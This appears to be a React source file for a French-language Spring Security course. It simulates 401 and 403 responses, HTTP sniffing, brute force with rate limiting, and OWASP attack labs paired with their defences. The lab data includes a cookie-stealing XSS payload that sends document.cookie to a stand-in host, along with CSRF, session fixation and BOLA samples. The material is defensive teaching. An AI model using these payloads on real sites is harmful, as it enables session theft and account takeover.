import React, { useEffect, useState } from 'react';
import { motion } from 'motion/react';
import {
  ShieldAlert,
  ShieldCheck,
  Lock,
  Unlock,
  Eye,
  AlertTriangle,
  CheckCircle2,
  XCircle,
  Zap,
  Play,
  RotateCcw,
} from 'lucide-react';
import { CHAPTERS } from '../../data/curriculum';
import { ChapterHeader } from '../../components/pedagogy/ChapterHeader';
import { InteractiveQuiz } from '../../components/pedagogy/InteractiveQuiz';
import { useSimulationStore } from '../../stores/useSimulationStore';
import {
  Decision401vs403Diagram,
  OwaspLayerDiagram,
} from '../../components/diagrams/ChapterDiagrams';

const chapter = CHAPTERS[0];

type AuthScenarioId = 'anonymous' | 'bad_password' | 'client_role' | 'orga_role';
type AttackType = 'xss' | 'csrf' | 'session_fixation' | 'session_hijacking' | 'bola';

const RESOURCE_SCENARIOS: Record<
  AuthScenarioId,
  {
    label: string;
    identity: string;
    authStep: string;
    authzStep: string;
    status: 200 | 401 | 403;
    title: string;
    explanation: string;
  }
> = {
  anonymous: {
    label: 'Visiteur anonyme',
    identity: 'Aucun header Authorization',
    authStep: 'Echec identification : utilisateur inconnu',
    authzStep: 'Non evalue (identite requise)',
    status: 401,
    title: '401 Unauthorized — « Qui etes-vous ? »',
    explanation:
      'Le client n’a fourni aucune preuve d’identite. Spring Security declenche AuthenticationEntryPoint avec un challenge WWW-Authenticate.',
  },
  bad_password: {
    label: 'Mot de passe erronne',
    identity: 'marc.orga : mauvais_mdp',
    authStep: 'Echec verification BCryptPasswordEncoder.matches()',
    authzStep: 'Interrompu avant autorisation',
    status: 401,
    title: '401 Unauthorized — Identifiants invalides',
    explanation:
      'L’utilisateur a tente de s’authentifier, mais la preuve (mot de passe) est fausse. L’identite n’est pas etablie -> 401.',
  },
  client_role: {
    label: 'Camille (ROLE_CLIENT)',
    identity: 'camille.client [ROLE_CLIENT]',
    authStep: 'Authentification reussie (SecurityContext rempli)',
    authzStep: 'Refus : POST /api/v1/events exige ROLE_ORGANISATEUR',
    status: 403,
    title: '403 Forbidden — « Je sais qui vous etes, mais vous n’avez pas le droit »',
    explanation:
      'L’authentification a reussi, mais l’autorisation echoue. Ne jamais renvoyer 401 ici : redemander le mot de passe ne changera pas les droits du compte.',
  },
  orga_role: {
    label: 'Marc (ROLE_ORGANISATEUR)',
    identity: 'marc.orga [ROLE_ORGANISATEUR]',
    authStep: 'Authentification reussie (SecurityContext rempli)',
    authzStep: 'Autorise : ROLE_ORGANISATEUR correspond a la regle',
    status: 200,
    title: '200 OK — Acces autorise au Controller',
    explanation:
      'Authentification ET autorisation sont valides. La requete atteint le controller EventPro qui cree l’evenement.',
  },
};

const ATTACK_LABS: Record<
  AttackType,
  {
    name: string;
    owaspTag: string;
    vulnerableScenario: string;
    vulnerablePayload: string;
    impact: string;
    protection: string;
    protectedCode: string;
  }
> = {
  xss: {
    name: 'XSS (Cross-Site Scripting)',
    owaspTag: 'Injection navigateur',
    vulnerableScenario:
      'Un organisateur malveillant saisit un script dans le titre d’un evenement : <script>fetch("https://evil.test?c="+document.cookie)</script>.',
    vulnerablePayload: '{"title": "Concert <script>stealCookies()</script>"}',
    impact:
      'Si le front affiche ce champ sans echappement, le script s’execute dans le navigateur des clients et vole leurs jetons accessibles en JS.',
    protection:
      'Echappement automatique React/Angular, en-tete Content-Security-Policy (CSP) et cookies marques HttpOnly (illisibles par JavaScript).',
    protectedCode: 'http.headers(h -> h.contentSecurityPolicy(csp -> csp.policyDirectives("default-src \'self\'")));',
  },
  csrf: {
    name: 'CSRF (Cross-Site Request Forgery)',
    owaspTag: 'Action forcee via cookie',
    vulnerableScenario:
      'Une page piegee declenche en arriere-plan un formulaire POST vers EventPro. Le navigateur attache automatiquement le cookie JSESSIONID.',
    vulnerablePayload: '<form action="https://api.eventpro.fr/api/v1/payments" method="POST">',
    impact:
      'Le serveur croit que l’action vient volontairement de l’utilisateur connecte.',
    protection:
      'Synchronizer Token Pattern (X-CSRF-TOKEN) pour les applications a sessions cookies, ou architecture REST STATELESS sans cookies (Authorization header explicite).',
    protectedCode: '.sessionManagement(s -> s.sessionCreationPolicy(SessionCreationPolicy.STATELESS))',
  },
  session_fixation: {
    name: 'Session Fixation',
    owaspTag: 'Identification de session imposee',
    vulnerableScenario:
      'Un attaquant force la victime a utiliser un JSESSIONID connu d’avance (ex: ?jsessionid=FIXED123) avant qu’elle ne se connecte.',
    vulnerablePayload: 'Cookie: JSESSIONID=FIXED_BY_ATTACKER',
    impact:
      'Si le serveur conserve le meme ID apres authentification, l’attaquant reutilise FIXED_BY_ATTACKER et detient la session authentifiee.',
    protection:
      'Spring Security regenere automatiquement l’ID de session a chaque authentification (sessionFixation().migrateSession() ou newSession()).',
    protectedCode: '.sessionManagement(s -> s.sessionFixation(sf -> sf.migrateSession()))',
  },
  session_hijacking: {
    name: 'Session Hijacking',
    owaspTag: 'Vol de jeton actif',
    vulnerableScenario:
      'Un attaquant intercepte un cookie JSESSIONID ou un header Authorization: Basic sur un Wi-Fi public en HTTP non chiffre.',
    vulnerablePayload: 'GET /api/v1/auth/me | Cookie: JSESSIONID=A93F8E12',
    impact:
      'Usurpation complete de l’identite jusqu’a expiration ou revocation.',
    protection:
      'HTTPS/TLS obligatoire + HSTS + flags HttpOnly, Secure et SameSite=Strict sur tout cookie sensible.',
    protectedCode: 'server.servlet.session.cookie.http-only=true\nserver.servlet.session.cookie.secure=true',
  },
  bola: {
    name: 'BOLA (Broken Object Level Authorization)',
    owaspTag: 'OWASP API1:2023',
    vulnerableScenario:
      'Camille (CLIENT #104) est authentifiee. Elle appelle GET /api/v1/reservations/105 (qui appartient a Lucas #105).',
    vulnerablePayload: 'GET /api/v1/reservations/105 (Authorization: Basic camille.client)',
    impact:
      'Spring Security valide que Camille a bien ROLE_CLIENT, mais si le service SQL ne filtre pas par proprietaire, Camille lit les billets de Lucas !',
    protection:
      'Toujours verifier l’appartenance metier en base via l’identite du SecurityContextHolder (findByIdAndOwnerUsername) ou @PreAuthorize.',
    protectedCode: 'return reservationRepo.findByIdAndUserUsername(id, authentication.getName())\n    .orElseThrow(() -> new AccessDeniedException("Acces interdit"));',
  },
};

export const Chapter1Fundamentals: React.FC = () => {
  const { setCustomCodeView, syncStepSnapshot } = useSimulationStore();
  const [scenarioId, setScenarioId] = useState<AuthScenarioId>('anonymous');
  const [isHttps, setIsHttps] = useState(false);
  const [rateLimitEnabled, setRateLimitEnabled] = useState(false);
  const [bruteAttempts, setBruteAttempts] = useState(0);
  const [bruteRunning, setBruteRunning] = useState(false);
  const [activeAttack, setActiveAttack] = useState<AttackType>('bola');
  const [showProtectedApi, setShowProtectedApi] = useState(false);

  const activeScenario = RESOURCE_SCENARIOS[scenarioId];
  const attack = ATTACK_LABS[activeAttack];

  useEffect(() => {
    const ch1Java =
      `@Configuration\n` +
      `@EnableWebSecurity\n` +
      `public class Chapter1DefenseInDepth {\n\n` +
      `    @Bean\n` +
      `    public SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {\n` +
      `        return http\n` +
      `            .requiresChannel(ch -> ch.anyRequest().requiresSecure()) // HTTPS\n` +
      `            .headers(h -> h.httpStrictTransportSecurity(hsts -> hsts.includeSubDomains(true)))\n` +
      `            .authorizeHttpRequests(auth -> auth\n` +
      `                .requestMatchers(HttpMethod.GET, "/api/v1/events/**").permitAll()\n` +
      `                .requestMatchers(HttpMethod.POST, "/api/v1/events/**").hasAnyRole("ORGANISATEUR", "ADMIN")\n` +
      `                .anyRequest().authenticated()\n` +
      `            )\n` +
      `            .httpBasic(Customizer.withDefaults())\n` +
      `            .build();\n` +
      `    }\n` +
      `}`;

    const highlights = isHttps ? [8, 9, 12] : [12, 15];
    setCustomCodeView(ch1Java, 'Chapter1DefenseInDepth.java', highlights);

    const isAuthed = scenarioId === 'client_role' || scenarioId === 'orga_role';
    const principal =
      scenarioId === 'client_role'
        ? 'camille.client'
        : scenarioId === 'orga_role'
          ? 'marc.orga'
          : null;
    const authorities =
      scenarioId === 'client_role'
        ? ['ROLE_CLIENT']
        : scenarioId === 'orga_role'
          ? ['ROLE_ORGANISATEUR']
          : [];

    const responseHeaders: Record<string, string> = {
      'Content-Type': 'application/json',
      ...(isHttps
        ? { 'Strict-Transport-Security': 'max-age=31536000; includeSubDomains' }
        : { 'X-Transport-Warning': 'HTTP non chiffre (canal vulnérable)' }),
      ...(activeScenario.status === 401
        ? { 'WWW-Authenticate': 'Basic realm="EventPro API"' }
        : {}),
    };

    syncStepSnapshot({
      componentId:
        activeScenario.status === 401
          ? 'rest-auth-entry-point'
          : activeScenario.status === 403
            ? 'rest-access-denied-handler'
            : 'controller-endpoint',
      payload: {
        direction: 'response',
        method: 'POST',
        path: '/api/v1/events',
        statusCode: activeScenario.status,
        statusText:
          activeScenario.status === 200
            ? 'OK'
            : activeScenario.status === 401
              ? 'Unauthorized'
              : 'Forbidden',
        headers: responseHeaders,
        body:
          activeScenario.status === 200
            ? '{"id": 42, "title": "Spring Summit Paris", "status": "PUBLISHED"}'
            : JSON.stringify(
                {
                  status: activeScenario.status,
                  error: activeScenario.status === 401 ? 'Unauthorized' : 'Forbidden',
                  message: activeScenario.title,
                  path: '/api/v1/events',
                },
                null,
                2
              ),
      },
      context: {
        authenticated: isAuthed,
        principal,
        authorities,
        credentialsCleared: isAuthed,
        authenticationType: isAuthed
          ? 'UsernamePasswordAuthenticationToken (authenticated=true)'
          : 'AnonymousAuthenticationToken',
        sessionPolicy: 'STATELESS',
        note: activeScenario.explanation,
      },
      databaseTrace:
        scenarioId === 'anonymous'
          ? null
          : {
              engine: 'PostgreSQL 16 (EventPro DB)',
              operation:
                scenarioId === 'bad_password'
                  ? 'SELECT'
                  : activeScenario.status === 403
                    ? 'DENIED'
                    : 'INSERT',
              sql:
                scenarioId === 'bad_password' || activeScenario.status === 403
                  ? 'SELECT id, username, password_hash, role FROM users WHERE username = $1;'
                  : 'INSERT INTO events (title, organizer_id, status) VALUES ($1, $2, $3) RETURNING id;',
              executionMs: scenarioId === 'orga_role' ? 6 : 3,
              note:
                scenarioId === 'bad_password'
                  ? 'Hash recupere puis rejete par BCryptPasswordEncoder.matches().'
                  : activeScenario.status === 403
                    ? 'AuthorizationFilter bloque avant toute ecriture en base.'
                    : 'Evenement persiste apres validation ROLE_ORGANISATEUR.',
            },
      highlightLines: highlights,
    });
  }, [setCustomCodeView, syncStepSnapshot, scenarioId, isHttps, activeScenario]);

  useEffect(() => {
    if (!bruteRunning) return;
    const timer = setInterval(() => {
      setBruteAttempts((prev) => {
        if (rateLimitEnabled && prev >= 5) {
          setBruteRunning(false);
          return 5;
        }
        if (prev >= 40) {
          setBruteRunning(false);
          return 40;
        }
        return prev + 1;
      });
    }, 110);
    return () => clearInterval(timer);
  }, [bruteRunning, rateLimitEnabled]);

  return (
    <div className="space-y-12">
      <ChapterHeader chapter={chapter} />

      {/* Section 1 : Authentification vs Autorisation & 401 vs 403 */}
      <section id="auth-vs-authz" className="space-y-5 scroll-mt-20">
        <div className="space-y-2">
          <h2 className="font-display text-xl font-semibold text-slate-900 dark:text-white">
            1. Authentification vs Autorisation &amp; HTTP 401 vs 403
          </h2>
          <p className="text-sm text-slate-600 dark:text-slate-300 leading-relaxed">
            L’<strong>authentification</strong> repond a la question <em>« Qui etes-vous ? »</em> en verifiant une preuve d’identite. L’<strong>autorisation</strong> repond ensuite a <em>« Qu’avez-vous le droit de faire ? »</em>. Simulez ci-dessous un appel vers <code className="font-mono text-xs text-[#528E2B] dark:text-[#6DB33F]">POST /api/v1/events</code> sur EventPro :
          </p>
        </div>

        <div className="rounded-xl border border-slate-200 dark:border-[#232936] bg-white dark:bg-[#12151C] p-5 space-y-5">
          <div className="flex flex-wrap gap-2">
            {(Object.keys(RESOURCE_SCENARIOS) as AuthScenarioId[]).map((key) => {
              const item = RESOURCE_SCENARIOS[key];
              const active = scenarioId === key;
              return (
                <button
                  key={key}
                  type="button"
                  onClick={() => setScenarioId(key)}
                  className={`px-3.5 py-2 rounded-lg text-xs font-medium border transition-colors cursor-pointer whitespace-nowrap ${
                    active
                      ? 'border-[#6DB33F] bg-[#6DB33F]/12 text-[#4B8325] dark:text-[#6DB33F]'
                      : 'border-slate-200 dark:border-[#262C3A] bg-slate-50 dark:bg-[#0E1117] text-slate-600 dark:text-slate-300'
                  }`}
                >
                  {item.label}
                </button>
              );
            })}
          </div>

          <Decision401vs403Diagram
            status={activeScenario.status}
            scenarioKey={scenarioId}
          />

          <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
            <div className="rounded-lg border border-slate-200 dark:border-[#232936] bg-slate-50 dark:bg-[#0E1117] p-4 space-y-1.5">
              <div className="text-xs text-slate-500 dark:text-slate-400">1. Identite recue</div>
              <div className="font-mono text-xs font-medium text-slate-900 dark:text-white">
                {activeScenario.identity}
              </div>
            </div>

            <div className="rounded-lg border border-slate-200 dark:border-[#232936] bg-slate-50 dark:bg-[#0E1117] p-4 space-y-1.5">
              <div className="text-xs text-slate-500 dark:text-slate-400">2. Authentification</div>
              <div className="text-xs font-medium text-slate-900 dark:text-slate-100">
                {activeScenario.authStep}
              </div>
            </div>

            <div className="rounded-lg border border-slate-200 dark:border-[#232936] bg-slate-50 dark:bg-[#0E1117] p-4 space-y-1.5">
              <div className="text-xs text-slate-500 dark:text-slate-400">3. Autorisation</div>
              <div className="text-xs font-medium text-slate-900 dark:text-slate-100">
                {activeScenario.authzStep}
              </div>
            </div>
          </div>

          <div
            className={`rounded-lg border p-4 flex items-start gap-3 ${
              activeScenario.status === 200
                ? 'border-emerald-500/40 bg-emerald-50/70 dark:bg-emerald-950/20'
                : activeScenario.status === 401
                  ? 'border-amber-500/40 bg-amber-50/70 dark:bg-amber-950/20'
                  : 'border-rose-500/40 bg-rose-50/70 dark:bg-rose-950/20'
            }`}
          >
            {activeScenario.status === 200 ? (
              <CheckCircle2 className="w-5 h-5 text-emerald-500 shrink-0 mt-0.5" />
            ) : activeScenario.status === 401 ? (
              <ShieldAlert className="w-5 h-5 text-amber-500 shrink-0 mt-0.5" />
            ) : (
              <XCircle className="w-5 h-5 text-rose-500 shrink-0 mt-0.5" />
            )}
            <div className="space-y-1">
              <div className="font-display text-sm font-semibold text-slate-900 dark:text-white">
                {activeScenario.title}
              </div>
              <p className="text-xs text-slate-700 dark:text-slate-300 leading-relaxed">
                {activeScenario.explanation}
              </p>
            </div>
          </div>
        </div>
      </section>

      {/* Section 2 : Roles, Moindre Privilege, CIA & Defense in Depth */}
      <section id="roles-cia" className="space-y-5 scroll-mt-20">
        <h2 className="font-display text-xl font-semibold text-slate-900 dark:text-white">
          2. Roles, Authorities, CIA et Defense in Depth
        </h2>

        <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
          <div className="rounded-xl border border-slate-200 dark:border-[#232936] bg-white dark:bg-[#12151C] p-4 space-y-2">
            <div className="text-xs font-semibold text-[#528E2B] dark:text-[#6DB33F]">
              Confidentialite · Integrite · Authenticite
            </div>
            <p className="text-xs text-slate-600 dark:text-slate-300 leading-relaxed">
              <strong>Confidentialite :</strong> seul le destinataire autorise lit la donnee (TLS, BCrypt).{' '}
              <strong>Integrite :</strong> aucune alteration en transit (HMAC/TLS).{' '}
              <strong>Authenticite :</strong> certitude sur l’emetteur.
            </p>
          </div>

          <div className="rounded-xl border border-slate-200 dark:border-[#232936] bg-white dark:bg-[#12151C] p-4 space-y-2">
            <div className="text-xs font-semibold text-sky-600 dark:text-sky-400">
              Roles vs Authorities &amp; Moindre Privilege
            </div>
            <p className="text-xs text-slate-600 dark:text-slate-300 leading-relaxed">
              Dans Spring Security, un <strong>role</strong> est une <code className="font-mono">GrantedAuthority</code> prefixee par <code className="font-mono">ROLE_</code> (ex: <code className="font-mono">ROLE_AGENT_CONTROLE</code>). Chaque compte ne recoit que les droits strictement necessaires a sa fonction.
            </p>
          </div>

          <div className="rounded-xl border border-slate-200 dark:border-[#232936] bg-white dark:bg-[#12151C] p-4 space-y-2">
            <div className="text-xs font-semibold text-amber-600 dark:text-amber-400">
              Defense in Depth (Defense en profondeur)
            </div>
            <p className="text-xs text-slate-600 dark:text-slate-300 leading-relaxed">
              Ne jamais compter sur un seul rempart : TLS reseau + filtres Spring Security + validation DTO + controle d’appartenance BOLA en couche service + hachage BCrypt en base.
            </p>
          </div>
        </div>
      </section>

      {/* Section 3 : HTTP vs HTTPS / TLS / HSTS */}
      <section id="http-vs-https" className="space-y-5 scroll-mt-20">
        <div className="flex flex-wrap items-center justify-between gap-3">
          <div>
            <h2 className="font-display text-xl font-semibold text-slate-900 dark:text-white">
              3. Simulation : Communication HTTP en clair vs HTTPS / TLS + HSTS
            </h2>
            <p className="text-sm text-slate-600 dark:text-slate-400 mt-0.5">
              Observez ce que capture un attaquant sur le meme reseau Wi-Fi lors d’une connexion EventPro.
            </p>
          </div>

          <div className="flex items-center p-1 rounded-lg bg-slate-100 dark:bg-[#12151C] border border-slate-200 dark:border-[#232936]">
            <button
              type="button"
              onClick={() => setIsHttps(false)}
              className={`inline-flex items-center gap-1.5 px-3 py-1.5 rounded-md text-xs font-medium cursor-pointer transition-colors ${
                !isHttps
                  ? 'bg-rose-500 text-white'
                  : 'text-slate-600 dark:text-slate-400'
              }`}
            >
              <Unlock className="w-3.5 h-3.5" />
              <span>HTTP (Port 80)</span>
            </button>
            <button
              type="button"
              onClick={() => setIsHttps(true)}
              className={`inline-flex items-center gap-1.5 px-3 py-1.5 rounded-md text-xs font-medium cursor-pointer transition-colors ${
                isHttps
                  ? 'bg-[#6DB33F] text-slate-950 font-semibold'
                  : 'text-slate-600 dark:text-slate-400'
              }`}
            >
              <Lock className="w-3.5 h-3.5" />
              <span>HTTPS + HSTS (Port 443)</span>
            </button>
          </div>
        </div>

        <div className="rounded-xl border border-slate-200 dark:border-[#232936] bg-white dark:bg-[#12151C] p-5 grid grid-cols-1 md:grid-cols-3 gap-4 items-center">
          <div className="rounded-lg border border-slate-200 dark:border-[#232936] bg-slate-50 dark:bg-[#0E1117] p-4 space-y-1.5">
            <div className="text-xs font-semibold text-slate-900 dark:text-white">Client Angular</div>
            <div className="font-mono text-[11px] text-slate-500 dark:text-slate-400 break-all">
              Authorization: Basic bWFyYy5vcmdhOk9yZ2EyMDI2
            </div>
          </div>

          <div
            className={`rounded-lg border p-4 space-y-2 ${
              isHttps
                ? 'border-emerald-500/40 bg-emerald-50/60 dark:bg-emerald-950/20'
                : 'border-rose-500/40 bg-rose-50/60 dark:bg-rose-950/20'
            }`}
          >
            <div className="flex items-center gap-2 text-xs font-semibold text-slate-900 dark:text-white">
              <Eye className={`w-4 h-4 ${isHttps ? 'text-emerald-500' : 'text-rose-500'}`} />
              <span>Sniffer reseau (Man-in-the-Middle)</span>
            </div>
            <div className="font-mono text-[11px] break-all text-slate-700 dark:text-slate-200">
              {isHttps
                ? 'TLS 1.3 Tunnel : 9f8a4c1b77d2e0... (illisible sans cle privee serveur)'
                : 'CAPTURE EN CLAIR -> user=marc.orga, pass=Orga2026 !'}
            </div>
          </div>

          <div className="rounded-lg border border-slate-200 dark:border-[#232936] bg-slate-50 dark:bg-[#0E1117] p-4 space-y-1.5">
            <div className="text-xs font-semibold text-slate-900 dark:text-white">Serveur EventPro</div>
            <div className="font-mono text-[11px] text-[#528E2B] dark:text-[#6DB33F]">
              {isHttps
                ? 'Strict-Transport-Security: max-age=31536000; includeSubDomains'
                : 'Alerte : aucun chiffrement actif sur le canal !'}
            </div>
          </div>
        </div>
      </section>

      {/* Section 4 : Brute Force & Laboratoire OWASP isolé */}
      <section id="owasp-attacks" className="space-y-6 scroll-mt-20">
        <h2 className="font-display text-xl font-semibold text-slate-900 dark:text-white">
          4. Visualisation Brute Force &amp; Bac a sable OWASP API
        </h2>

        {/* Brute Force Simulator */}
        <div className="rounded-xl border border-slate-200 dark:border-[#232936] bg-white dark:bg-[#12151C] p-5 space-y-4">
          <div className="flex flex-wrap items-center justify-between gap-3">
            <div>
              <h3 className="font-display text-base font-semibold text-slate-900 dark:text-white">
                Simulation d’attaque Brute Force sur /api/v1/auth/me
              </h3>
              <p className="text-xs text-slate-500 dark:text-slate-400">
                Comparez un endpoint sans limitation avec un endpoint protege par Rate Limiting (HTTP 429).
              </p>
            </div>
            <div className="flex items-center gap-2">
              <button
                type="button"
                onClick={() => {
                  setRateLimitEnabled(!rateLimitEnabled);
                  setBruteAttempts(0);
                  setBruteRunning(false);
                }}
                className={`px-3 py-1.5 rounded-lg text-xs font-medium border cursor-pointer transition-colors ${
                  rateLimitEnabled
                    ? 'border-[#6DB33F] bg-[#6DB33F]/15 text-[#528E2B] dark:text-[#6DB33F]'
                    : 'border-slate-200 dark:border-[#262C3A] text-slate-600 dark:text-slate-300'
                }`}
              >
                {rateLimitEnabled ? 'Rate Limiting : ACTIF (max 5)' : 'Rate Limiting : DESACTIVE'}
              </button>

              <button
                type="button"
                onClick={() => {
                  setBruteAttempts(0);
                  setBruteRunning(true);
                }}
                className="inline-flex items-center gap-1.5 px-3 py-1.5 rounded-lg text-xs font-semibold bg-[#6DB33F] text-slate-950 hover:bg-[#5FA034] cursor-pointer"
              >
                <Play className="w-3.5 h-3.5" />
                <span>Lancer l’attaque</span>
              </button>

              <button
                type="button"
                onClick={() => {
                  setBruteRunning(false);
                  setBruteAttempts(0);
                }}
                className="p-1.5 rounded-lg text-slate-500 hover:text-slate-900 dark:hover:text-white cursor-pointer"
                aria-label="Reinitialiser"
              >
                <RotateCcw className="w-4 h-4" />
              </button>
            </div>
          </div>

          <div className="space-y-2">
            <div className="flex items-center justify-between text-xs font-mono tabular-nums">
              <span className="text-slate-600 dark:text-slate-300">
                Tentatives envoyees : {bruteAttempts} / 40
              </span>
              <span className={rateLimitEnabled && bruteAttempts >= 5 ? 'text-emerald-500 font-semibold' : 'text-amber-500'}>
                {rateLimitEnabled && bruteAttempts >= 5
                  ? 'IP bloquee -> HTTP 429 Too Many Requests'
                  : bruteAttempts > 0
                    ? 'Requetes 401 acceptees en rafale...'
                    : 'En attente'}
              </span>
            </div>
            <div className="h-2.5 rounded-full bg-slate-100 dark:bg-[#0E1117] overflow-hidden border border-slate-200 dark:border-[#232936]">
              <motion.div
                className={`h-full ${
                  rateLimitEnabled && bruteAttempts >= 5 ? 'bg-emerald-500' : 'bg-rose-500'
                }`}
                animate={{ width: `${(bruteAttempts / 40) * 100}%` }}
                transition={{ duration: 0.1 }}
              />
            </div>
          </div>
        </div>

        {/* Isolated OWASP Attack Sandbox */}
        <div className="rounded-xl border border-slate-200 dark:border-[#232936] bg-white dark:bg-[#12151C] p-5 space-y-5">
          <div className="flex flex-wrap items-center justify-between gap-3">
            <div>
              <h3 className="font-display text-base font-semibold text-slate-900 dark:text-white">
                Comparateur API Vulnerable vs Protegee (Environnement isole)
              </h3>
              <p className="text-xs text-slate-500 dark:text-slate-400">
                Selectionnez une faille classique et basculez vers la contre-mesure Spring Security.
              </p>
            </div>

            <button
              type="button"
              onClick={() => setShowProtectedApi(!showProtectedApi)}
              className={`inline-flex items-center gap-1.5 px-3.5 py-1.5 rounded-lg text-xs font-semibold cursor-pointer transition-colors ${
                showProtectedApi
                  ? 'bg-emerald-500 text-slate-950'
                  : 'bg-rose-500 text-white'
              }`}
            >
              {showProtectedApi ? <ShieldCheck className="w-3.5 h-3.5" /> : <Zap className="w-3.5 h-3.5" />}
              <span>{showProtectedApi ? 'Mode : API Protegee' : 'Mode : API Vulnerable'}</span>
            </button>
          </div>

          <div className="flex flex-wrap gap-2">
            {(Object.keys(ATTACK_LABS) as AttackType[]).map((key) => {
              const item = ATTACK_LABS[key];
              const active = activeAttack === key;
              return (
                <button
                  key={key}
                  type="button"
                  onClick={() => setActiveAttack(key)}
                  className={`px-3 py-1.5 rounded-lg text-xs font-medium border transition-colors cursor-pointer ${
                    active
                      ? 'border-[#6DB33F] bg-[#6DB33F]/12 text-[#4B8325] dark:text-[#6DB33F]'
                      : 'border-slate-200 dark:border-[#262C3A] bg-slate-50 dark:bg-[#0E1117] text-slate-600 dark:text-slate-300'
                  }`}
                >
                  {item.name}
                </button>
              );
            })}
          </div>

          <OwaspLayerDiagram
            attackKey={activeAttack}
            protectedMode={showProtectedApi}
          />

          <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
            <div className="rounded-lg border border-slate-200 dark:border-[#232936] bg-slate-50 dark:bg-[#0E1117] p-4 space-y-2.5">
              <div className="flex items-center justify-between text-xs">
                <span className="font-semibold text-slate-900 dark:text-white">{attack.name}</span>
                <span className="font-mono text-slate-500 dark:text-slate-400">{attack.owaspTag}</span>
              </div>
              <p className="text-xs text-slate-600 dark:text-slate-300 leading-relaxed">
                {attack.vulnerableScenario}
              </p>
              <pre className="font-mono text-[11px] p-2.5 rounded bg-white dark:bg-[#0B0D11] border border-slate-200 dark:border-[#232936] overflow-x-auto text-rose-600 dark:text-rose-400">
                {attack.vulnerablePayload}
              </pre>
            </div>

            <div
              className={`rounded-lg border p-4 space-y-2.5 ${
                showProtectedApi
                  ? 'border-emerald-500/40 bg-emerald-50/50 dark:bg-emerald-950/20'
                  : 'border-amber-500/40 bg-amber-50/50 dark:bg-amber-950/20'
              }`}
            >
              <div className="flex items-center gap-2 text-xs font-semibold text-slate-900 dark:text-white">
                {showProtectedApi ? (
                  <ShieldCheck className="w-4 h-4 text-emerald-500" />
                ) : (
                  <AlertTriangle className="w-4 h-4 text-amber-500" />
                )}
                <span>{showProtectedApi ? 'Contre-mesure active' : 'Impact sans protection'}</span>
              </div>
              <p className="text-xs text-slate-700 dark:text-slate-300 leading-relaxed">
                {showProtectedApi ? attack.protection : attack.impact}
              </p>
              <pre className="font-mono text-[11px] p-2.5 rounded bg-white dark:bg-[#0B0D11] border border-slate-200 dark:border-[#232936] overflow-x-auto text-slate-800 dark:text-slate-200">
                {attack.protectedCode}
              </pre>
            </div>
          </div>
        </div>
      </section>

      <InteractiveQuiz
        chapter={chapter}
        nextChapterRoute="/chapitre/architecture"
        nextChapterLabel="Chapitre 02 : Architecture interne"
      />
    </div>
  );
};
